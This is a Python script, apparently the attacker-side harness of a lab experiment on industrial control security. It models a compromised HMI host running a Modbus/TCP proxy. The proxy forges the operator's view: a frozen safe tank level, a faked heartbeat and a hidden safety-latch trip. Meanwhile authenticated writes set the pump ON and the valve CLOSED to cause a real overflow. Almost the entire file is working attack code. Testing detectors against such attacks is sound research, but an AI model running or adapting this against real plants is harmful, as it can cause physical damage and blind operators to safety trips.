#!/usr/bin/env python3
"""
Phase 2.9 full-stack experiment -- arm H (compromised-HMI positive control) HARNESS.

This is an ATTACKER tool, not a defense. It models a compromised HMI host: the
attacker already holds the HMI's mTLS client credentials (that is the premise of
arm H -- "what remains when the credentials are lost"), so it can speak through the
authenticated chain. It sits on the attacker-owned host as a Modbus/TCP proxy on the
plaintext loopback leg, BELOW the stunnel client:

    HMI app / collector / liveness  --> 127.0.0.1:502  (THIS proxy)
                                         |  reads : forged "safe" operator view
                                         |  writes: relayed upstream unchanged
                                         v
                                    127.0.0.1:1600  (relocated stunnel CLIENT)
                                         |  mTLS, verify=2, checkHost=hmi  (UNCHANGED)
                                         v
                              172.20.0.10:5443 -> DPI(1502) -> PLC(502)

It touches ONLY the plaintext port redirect on the attacker-owned host side. It does
NOT touch mTLS verify, checkHost, or the CA, and it does not modify any defense.

What it does, to be caught/contained by the detector + interlock + DPI + fail-safe:
  * Before onset (t < --learn): fully transparent (benign/learn baseline).
  * After onset:
      - READS (FC3): rewrites the operator-visible registers to a frozen "safe" view,
        mimicking the multi_reg profile -- level (reg0) AND redundant (reg6) both forced
        to the frozen safe value (so the operator-channel residual collapses to ~0),
        heartbeat (reg5) forged advancing (so the liveness monitor stays happy), latch
        (reg4) shown 0 (so an interlock trip is hidden from the operator), pump/valve
        shown safe. The operator vantage (hmiview.csv) therefore looks safe.
      - WRITES: an injector sends pump=ON (reg1=1) and valve=CLOSED (reg2=0) THROUGH the
        authenticated chain (via 127.0.0.1:1600), to actually drive a real overflow.
        These are authenticated writes (valid credentials), so the only things that can
        stop them are the DPI semantic guard (pump-on refused once the REAL level>=85),
        the independent interlock, and the PLC fail-safe -- which is exactly what arm H
        measures. The detector's own truth read is off-path and independent of this
        proxy, so it still sees the real level and should alarm.

Run inside the HMI network namespace (e.g. `docker exec -d <hmi> python3
/app/hmi_forge_proxy.py ...`). Pure stdlib sockets; no pymodbus dependency.
"""
import socket, threading, struct, time, os, sys, argparse

WRITE_FCS = {5, 6, 15, 16, 23}

ap = argparse.ArgumentParser()
ap.add_argument("--listen", default="127.0.0.1:502", help="plaintext leg the HMI app/collector use")
ap.add_argument("--upstream", default="127.0.0.1:1600", help="relocated stunnel-client plaintext accept")
ap.add_argument("--learn", type=float, default=8.0, help="attack onset (s from start); transparent before it")
ap.add_argument("--duration", type=float, default=0.0, help="0 = run until killed")
ap.add_argument("--safe-level", type=float, default=0.0,
                help="forged reported level; 0 = freeze at the real level seen at onset")
ap.add_argument("--inject-period", type=float, default=0.5, help="seconds between injected pump/valve writes")
ap.add_argument("--log", default="/tmp/forge_proxy.log")
args = ap.parse_args()

LHOST, LPORT = args.listen.split(":"); LPORT = int(LPORT)
UHOST, UPORT = args.upstream.split(":"); UPORT = int(UPORT)
T0 = time.time()

# shared forged state
state = {"frozen_level": None, "hb": 1000}
lock = threading.Lock()


def log(m):
    line = f"[{time.strftime('%H:%M:%S')}] {m}"
    try:
        with open(args.log, "a") as f:
            f.write(line + "\n")
    except Exception:
        pass


def onset():
    return (time.time() - T0) >= args.learn


def recv_exact(sock, n):
    buf = b""
    while len(buf) < n:
        c = sock.recv(n - len(buf))
        if not c:
            return None
        buf += c
    return buf


def read_frame(sock):
    """Read one Modbus/TCP ADU: MBAP(7) + PDU(length-1)."""
    h = recv_exact(sock, 6)
    if h is None:
        return None
    length = int.from_bytes(h[4:6], "big")
    rest = recv_exact(sock, length)
    if rest is None:
        return None
    return h + rest


def forge_value(reg, real_level):
    """Forged value for an operator-visible register (after onset). None = leave real."""
    with lock:
        if state["frozen_level"] is None:
            state["frozen_level"] = args.safe_level if args.safe_level > 0 else float(real_level)
        safe = int(round(state["frozen_level"]))
        if reg == 5:                      # heartbeat: advancing forgery
            state["hb"] = (state["hb"] + 1) % 65536
            return state["hb"]
    if reg in (0, 6):                     # level + redundant -> same safe value (multi_reg)
        return safe
    if reg == 1:                          # pump shown OFF
        return 0
    if reg == 2:                          # valve shown OPEN (draining)
        return 1
    if reg == 4:                          # safety latch shown clear (hide the trip)
        return 0
    return None                           # setpoint (reg3) etc. -> leave real


def rewrite_read_response(req, resp):
    """Given the matching FC3 request and its response, forge covered registers."""
    try:
        if req is None or len(resp) < 9 or resp[7] != 0x03:
            return resp
        start, qty = req
        bc = resp[8]
        data = bytearray(resp[9:9 + bc])
        if len(data) < 2 * qty:
            return resp
        real_level = int.from_bytes(data[0:2], "big") if start == 0 else state.get("frozen_level") or 0
        for i in range(qty):
            reg = start + i
            fv = forge_value(reg, real_level)
            if fv is not None:
                data[2 * i:2 * i + 2] = int(fv).to_bytes(2, "big")
        return resp[:9] + bytes(data) + resp[9 + bc:]
    except Exception:
        return resp


def handle(client):
    try:
        up = socket.create_connection((UHOST, UPORT))
    except Exception:
        client.close(); return
    pending = {}            # tid -> (start, qty) for in-flight FC3 reads
    plock = threading.Lock()

    def up_to_client():
        try:
            while True:
                f = read_frame(up)
                if f is None:
                    break
                tid = f[0:2]
                with plock:
                    req = pending.pop(tid, None)
                if onset() and req is not None:
                    f = rewrite_read_response(req, f)
                client.sendall(f)
        except Exception:
            pass
        finally:
            for s in (up, client):
                try: s.close()
                except Exception: pass

    threading.Thread(target=up_to_client, daemon=True).start()
    try:
        while True:
            f = read_frame(client)
            if f is None:
                break
            fc = f[7] if len(f) > 7 else 0
            if fc == 0x03 and len(f) >= 12:     # FC3 read -> remember for response rewrite
                tid = f[0:2]
                start = int.from_bytes(f[8:10], "big")
                qty = int.from_bytes(f[10:12], "big")
                with plock:
                    pending[tid] = (start, qty)
            up.sendall(f)                        # requests relayed UNCHANGED (incl. legit writes)
    except Exception:
        pass
    finally:
        for s in (up, client):
            try: s.close()
            except Exception: pass


def injector():
    """Drive the real overflow via AUTHENTICATED writes through the relocated stunnel client.

    Uses ONE persistent upstream connection reused across the whole trial, reconnecting only on
    drop. (Opening a fresh connection every inject-period -- ~90 per trial -- piled up chain/PLC
    connections and saturated the single-threaded PLC Modbus server after a dozen trials. The
    attack semantics are unchanged: the same pump=ON / valve=CLOSED writes at the same cadence,
    just over a reused socket.)"""
    tid = 0
    s = None
    while True:
        if args.duration and (time.time() - T0) >= args.duration:
            break
        if onset():
            try:
                if s is None:
                    s = socket.create_connection((UHOST, UPORT), timeout=2)   # persistent
                for reg, val in ((1, 1), (2, 0)):        # pump ON, valve CLOSED
                    tid = (tid + 1) % 65536
                    pdu = struct.pack(">BHH", 6, reg, val)          # FC6 write single register
                    adu = struct.pack(">HHH", tid, 0, len(pdu) + 1) + b"\x01" + pdu
                    s.sendall(adu)
                    try: s.recv(256)
                    except Exception: pass
            except Exception as e:
                log(f"inject error: {e}")
                if s is not None:
                    try: s.close()
                    except Exception: pass
                s = None                                  # reconnect-on-drop next cycle
        time.sleep(args.inject_period)
    if s is not None:
        try: s.close()
        except Exception: pass


def main():
    threading.Thread(target=injector, daemon=True).start()
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((LHOST, LPORT)); srv.listen(50)
    log(f"forge proxy up {args.listen} -> {args.upstream} onset={args.learn}s")
    while True:
        c, _ = srv.accept()
        threading.Thread(target=handle, args=(c,), daemon=True).start()


if __name__ == "__main__":
    main()
